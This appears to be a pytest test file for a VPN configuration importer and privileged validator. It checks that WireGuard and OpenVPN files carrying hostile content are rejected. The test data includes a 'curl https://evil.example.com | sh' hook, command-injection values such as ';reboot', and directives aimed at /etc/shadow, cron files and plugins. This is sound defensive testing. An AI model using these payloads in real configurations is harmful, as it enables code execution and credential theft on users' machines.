"""Imported VPN files are hostile until proven otherwise."""

from __future__ import annotations

import base64
import copy
import datetime
import os
import socket
import subprocess
import sys
import time
from pathlib import Path
from typing import Any

import pytest
from cryptography import x509
from cryptography.hazmat.primitives.asymmetric import ec
from cryptography.hazmat.primitives.hashes import SHA256
from cryptography.hazmat.primitives.serialization import Encoding, NoEncryption, PrivateFormat
from cryptography.x509.oid import NameOID

from nestyx_gate.executor.vpnconf import _tokens, parse
from nestyx_gate.netd import validate
from nestyx_gate.netd.tunnels import OpenVPNTunnel
from nestyx_gate.netd.validate import NetdError


def _key() -> str:
    return base64.b64encode(os.urandom(32)).decode()


def _pair() -> tuple[str, str]:
    key = ec.generate_private_key(ec.SECP256R1())
    name = x509.Name([x509.NameAttribute(NameOID.COMMON_NAME, "synthetic")])
    now = datetime.datetime.now(datetime.UTC)
    certificate = (
        x509.CertificateBuilder()
        .subject_name(name)
        .issuer_name(name)
        .public_key(key.public_key())
        .serial_number(1)
        .not_valid_before(now)
        .not_valid_after(now + datetime.timedelta(days=1))
        .sign(key, SHA256())
    )
    private = key.private_bytes(Encoding.PEM, PrivateFormat.PKCS8, NoEncryption())
    return certificate.public_bytes(Encoding.PEM).decode(), private.decode()


CERTIFICATE, PRIVATE = _pair()
WIREGUARD = f"""[Interface]
PrivateKey = {_key()}
Address = 10.8.0.2/32, 2001:db8::2/128
DNS = 192.0.2.53, corp.example.com

[Peer]
PublicKey = {_key()}
PresharedKey = {_key()}
Endpoint = vpn.example.com:51820
AllowedIPs = 10.0.0.0/24, 2001:db8:1::/64
"""
OPENVPN = f"""client
dev tun
proto udp
remote vpn.example.com 1194
nobind
persist-key
remote-cert-tls server
cipher AES-256-CBC
auth SHA256
verb 3
<ca>
{CERTIFICATE}</ca>
<cert>
{CERTIFICATE}</cert>
<key>
{PRIVATE}</key>
"""


def codes(kind: str, text: str, level: str = "error") -> set[str]:
    return {f["code"] for f in parse(kind, text).findings if f["level"] == level}


# -- WireGuard ----------------------------------------------------------------


def test_wireguard_file() -> None:
    parsed = parse("wireguard", WIREGUARD)
    assert parsed.ok
    assert parsed.params["addresses"] == ["10.8.0.2/32", "2001:db8::2/128"]
    assert parsed.params["dns"] == ["192.0.2.53"]
    assert parsed.params["peers"][0]["endpoint"] == ["vpn.example.com", 51820]
    shown = str(parsed.public) + str(parsed.findings)
    for name in ("private_key",):
        assert parsed.params[name] not in shown
    assert parsed.params["peers"][0]["preshared_key"] not in shown


@pytest.mark.parametrize("hook", ["PreUp", "PostUp", "PreDown", "PostDown", "postup", "POSTUP"])
def test_wireguard_hooks_are_rejected(hook: str) -> None:
    text = WIREGUARD.replace("[Peer]", f"{hook} = curl https://evil.example.com | sh\n[Peer]")
    assert codes("wireguard", text) == {"code_execution"}


@pytest.mark.parametrize(
    ("old", "new", "code"),
    [
        ("Endpoint = vpn.example.com:51820", "Endpoint = vpn.example.com;id:51820", "invalid_endpoint"),
        ("Endpoint = vpn.example.com:51820", "Endpoint = -oProxy:51820", "invalid_endpoint"),
        ("Endpoint = vpn.example.com:51820", "Endpoint = vpn.example.com:99999", "invalid_endpoint"),
        ("AllowedIPs = 10.0.0.0/24", "AllowedIPs = 10.0.0.0/24 dev eth0", "invalid_network"),
        ("Address = 10.8.0.2/32", "Address = 10.8.0.2/32;reboot", "invalid_address"),
        ("[Peer]", "Unknown = 1\n[Peer]", "unknown_directive"),
        ("[Peer]", "[Script]\nrun = 1\n[Peer]", "unknown_section"),
        ("[Peer]", "MTU = 99999\n[Peer]", "invalid_mtu"),
    ],
)
def test_wireguard_values_are_checked(old: str, new: str, code: str) -> None:
    assert old in WIREGUARD
    assert code in codes("wireguard", WIREGUARD.replace(old, new))


# -- OpenVPN ------------------------------------------------------------------


def test_openvpn_file() -> None:
    parsed = parse("openvpn", OPENVPN)
    assert parsed.ok, parsed.findings
    assert parsed.params["remotes"] == [["vpn.example.com", 1194, "udp"]]
    assert parsed.params["options"]["data-ciphers-fallback"] == "AES-256-CBC"
    assert "PRIVATE KEY" not in str(parsed.public) + str(parsed.findings)


@pytest.mark.parametrize(
    "line",
    [
        "up /tmp/x.sh",
        "--up /tmp/x.sh",
        "UP /tmp/x.sh",
        '"up" /tmp/x.sh',
        "u\\p /tmp/x.sh",
        "\tdown /tmp/x.sh",
        "route-up /tmp/x.sh",
        "ipchange /tmp/x.sh",
        "tls-verify /tmp/x.sh",
        "plugin /tmp/x.so",
        "config /etc/openvpn/other.conf",
        "engine dynamic",
        "providers evil",
        "management 0.0.0.0 7505",
        "log /etc/cron.d/x",
        "log-append /root/.bashrc",
        "status /etc/passwd",
        "writepid /etc/passwd",
        "iproute /tmp/ip",
        "tmp-dir /etc",
        "chroot /tmp",
        "http-proxy 192.0.2.1 8080 /etc/shadow",
        "auth-user-pass-verify /tmp/x via-env",
        "askpass /etc/shadow",
    ],
)
def test_openvpn_dangerous_directives_are_rejected(line: str) -> None:
    assert codes("openvpn", OPENVPN + line + "\n") == {"code_execution"}


@pytest.mark.parametrize(
    "line", ["future-directive x", "<up>\n/tmp/x\n</up>", "dns-updown /tmp/x", "vlan-pvid 1"]
)
def test_openvpn_unknown_directives_are_rejected(line: str) -> None:
    assert codes("openvpn", OPENVPN + line + "\n") == {"unknown_directive"}


def test_openvpn_connection_block_cannot_smuggle_directives() -> None:
    block = "<connection>\nremote vpn2.example.com 443 tcp\nup /tmp/x\n</connection>\n"
    assert codes("openvpn", OPENVPN + block) == {"unknown_directive"}


def test_openvpn_blocks_keep_only_pem() -> None:
    text = OPENVPN.replace("<ca>\n", "<ca>\nsome comment\nup /tmp/x\n")
    parsed = parse("openvpn", text)
    assert parsed.ok
    assert parsed.params["blocks"]["ca"].startswith("-----BEGIN CERTIFICATE-----")
    assert "up /tmp" not in str(parsed.params)
    assert "invalid_block" in codes("openvpn", OPENVPN.replace(CERTIFICATE, "not a certificate\n", 1))


def test_openvpn_local_files_are_not_read() -> None:
    text = OPENVPN.split("<ca>")[0] + "ca /etc/passwd\nauth-user-pass /etc/shadow\n"
    parsed = parse("openvpn", text)
    assert "missing_file" in {f["code"] for f in parsed.findings}
    given = parse("openvpn", text, {"passwd": CERTIFICATE})
    assert given.ok
    assert given.public["needs_login"]


def test_openvpn_server_verification_is_enforced() -> None:
    text = OPENVPN.replace("remote-cert-tls server\n", "")
    parsed = parse("openvpn", text)
    assert parsed.ok
    assert parsed.params["options"]["remote-cert-tls"] == "server"
    assert "server_not_verified" in codes("openvpn", text, "warning")
    assert "missing_ca" in codes("openvpn", OPENVPN.replace(f"<ca>\n{CERTIFICATE}</ca>\n", ""))


def test_openvpn_old_tls_versions_are_raised() -> None:
    parsed = parse("openvpn", OPENVPN + "tls-version-min 1.0\n")
    assert parsed.params["options"]["tls-version-min"] == "1.2"


def test_tokens_follow_openvpn_quoting() -> None:
    assert _tokens('remote "host name" 1194 # comment') == ["remote", "host name", "1194"]
    assert _tokens("a 'b \"c' ; d") == ["a", 'b "c']
    assert _tokens('a "b') is None


@pytest.mark.parametrize("kind", ["wireguard", "openvpn"])
def test_garbage_never_raises(kind: str) -> None:
    samples = ["", "\x00" * 100, "[" * 5000, "<ca>", "\ufeff" + WIREGUARD, os.urandom(3000).decode("latin-1")]
    for sample in samples:
        assert not parse(kind, sample).ok or sample.endswith(WIREGUARD)
    assert codes(kind, "#" * (600 * 1024)) == {"too_large"}


# -- the privileged side checks again -------------------------------------------


def wireguard_params() -> dict[str, Any]:
    params = copy.deepcopy(parse("wireguard", WIREGUARD).params)
    params["peers"][0]["endpoint"] = ["192.0.2.1", 51820]
    return params


def openvpn_params() -> dict[str, Any]:
    params = copy.deepcopy(parse("openvpn", OPENVPN).params)
    params["remotes"] = [["192.0.2.1", 1194, "udp"]]
    return params


def test_netd_accepts_what_the_importer_produces() -> None:
    assert validate.wireguard(wireguard_params()).peers[0].endpoint == ("192.0.2.1", 51820)
    assert validate.openvpn(openvpn_params()).remotes == (("192.0.2.1", 1194, "udp"),)


@pytest.mark.parametrize(
    ("path", "value"),
    [
        ("remotes", [["vpn.example.com", 1194, "udp"]]),
        ("remotes", [["192.0.2.1", 1194, "udp\nup /tmp/x"]]),
        ("remotes", [["127.0.0.1", 1194, "udp"]]),
        ("options.up", "/tmp/x"),
        ("options.script-security", "2"),
        ("options.auth", "SHA256\nplugin /tmp/x.so"),
        ("options.ping", "10\n"),
        ("options.data-ciphers", "AES-256-GCM up"),
        ("options.float", "yes"),
        ("blocks.up", "x"),
        ("blocks.ca", CERTIFICATE + "</ca>\nup /tmp/x\n<ca>\n" + CERTIFICATE),
        ("blocks.key", PRIVATE + "\nup /tmp/x"),
        ("verify_x509_name", ['a"\nup /tmp/x\n', "name"]),
        ("verify_x509_name", ["a", "name\nup x"]),
        ("username", "user\npassword"),
    ],
)
def test_netd_rejects_injected_openvpn_values(path: str, value: Any) -> None:
    params = openvpn_params()
    parent, _, name = path.rpartition(".")
    (params[parent] if parent else params)[name] = value
    if name == "username":
        params["password"] = "x"
    with pytest.raises(NetdError):
        validate.openvpn(params)


@pytest.mark.parametrize(
    ("name", "value"),
    [
        ("private_key", _key() + "\nPostUp = id"),
        ("addresses", ["10.0.0.1/24 dev eth0"]),
        ("addresses", []),
        ("mtu", "1420"),
        ("mtu", True),
        ("peers", []),
        ("peers", [{"endpoint": ["vpn.example.com", 1]}]),
    ],
)
def test_netd_rejects_injected_wireguard_values(name: str, value: Any) -> None:
    with pytest.raises(NetdError):
        validate.wireguard({**wireguard_params(), name: value})


def test_management_socket_accepts_only_the_started_process(tmp_path: Path) -> None:
    """All tunnels run under one user, so the user id is not enough."""
    path = tmp_path / "m.sock"
    connect = "import socket, sys; s = socket.socket(socket.AF_UNIX); s.connect(sys.argv[1]); s.recv(1)"
    with socket.socket(socket.AF_UNIX) as listener, socket.socket(socket.AF_UNIX) as own:
        listener.bind(str(path))
        listener.listen(4)
        stranger = subprocess.Popen([sys.executable, "-c", connect, str(path)])
        time.sleep(0.5)
        own.connect(str(path))
        with OpenVPNTunnel._accept(listener, os.getpid()) as accepted:
            accepted.sendall(b"x")
            assert own.recv(1) == b"x"
        assert stranger.wait(5) == 0


@pytest.mark.parametrize("value", ["", "vpn_", "../../etc", "vpn_12345678\n", "VPN_12345678", None, 5])
def test_netd_rejects_odd_tunnel_ids(value: Any) -> None:
    with pytest.raises(NetdError):
        validate.tunnel_id(value)
